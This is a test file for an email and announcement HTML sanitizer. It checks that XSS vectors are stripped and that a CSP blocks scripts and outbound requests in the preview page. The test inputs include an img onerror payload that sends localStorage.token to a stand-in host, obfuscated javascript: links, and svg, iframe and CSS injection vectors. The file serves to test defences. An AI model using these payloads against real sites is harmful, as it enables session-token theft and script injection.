import { describe, expect, it } from 'vitest';
import { sanitizeEmailHtml, sanitizeNoticeHtml } from '../src/utils/html-sanitize-utils';
import emailHtmlTemplate from '../src/template/email-html';

describe('email HTML sanitization', () => {
	it('removes executable markup and unsafe URLs', () => {
		const sanitized = sanitizeEmailHtml(`
			<img src="x" onerror="fetch('https://evil.test/' + localStorage.token)">
			<a href="java\nscript:alert(1)">click</a>
			<svg onload="alert(1)"></svg>
			<iframe srcdoc="<script>alert(1)</script>"></iframe>
			<p style="background:url(javascript:alert(1))">safe text</p>
		`);

		expect(sanitized).toContain('safe text');
		expect(sanitized).not.toMatch(/onerror|javascript:|<svg|<iframe|<script/i);
		expect(sanitizeEmailHtml('<p>hello</p>')).toBe('<p>hello</p>');
	});

	it('renders the public preview with scripts and outbound requests disabled', () => {
		const page = emailHtmlTemplate('<p>hello</p>', 'https://assets.example.com');

		expect(page).toContain("script-src 'none'");
		expect(page).toContain("connect-src 'none'");
		expect(page).not.toContain('<script');
	});
});

describe('announcement allowlist', () => {
	it('preserves formatting and safe links without arbitrary attributes or active content', () => {
		const safe = sanitizeNoticeHtml('hello<br><ul><li><b>News</b></li></ul>' +
			'<a href="https://example.com" target="x" data-x="bad">link</a>' +
			'<a href="java&#10;script:alert(1)">unsafe</a><a href="//example.com">relative</a>' +
			'<svg><script>bad</script></svg><math>bad</math><style>bad</style><form><input></form>' +
			'&lt;img src=x&gt;');
		expect(safe).toContain('<ul><li><b>News</b></li></ul>');
		expect(safe).toContain('href="https://example.com"');
		expect(safe).toContain('rel="noopener noreferrer"');
		expect(safe).toContain('<a>unsafe</a><a>relative</a>');
		expect(safe).not.toMatch(/<img|<svg|<form|<style|<input|bad|data-x/i);
		expect(sanitizeNoticeHtml(safe)).toBe(safe);
	});
});
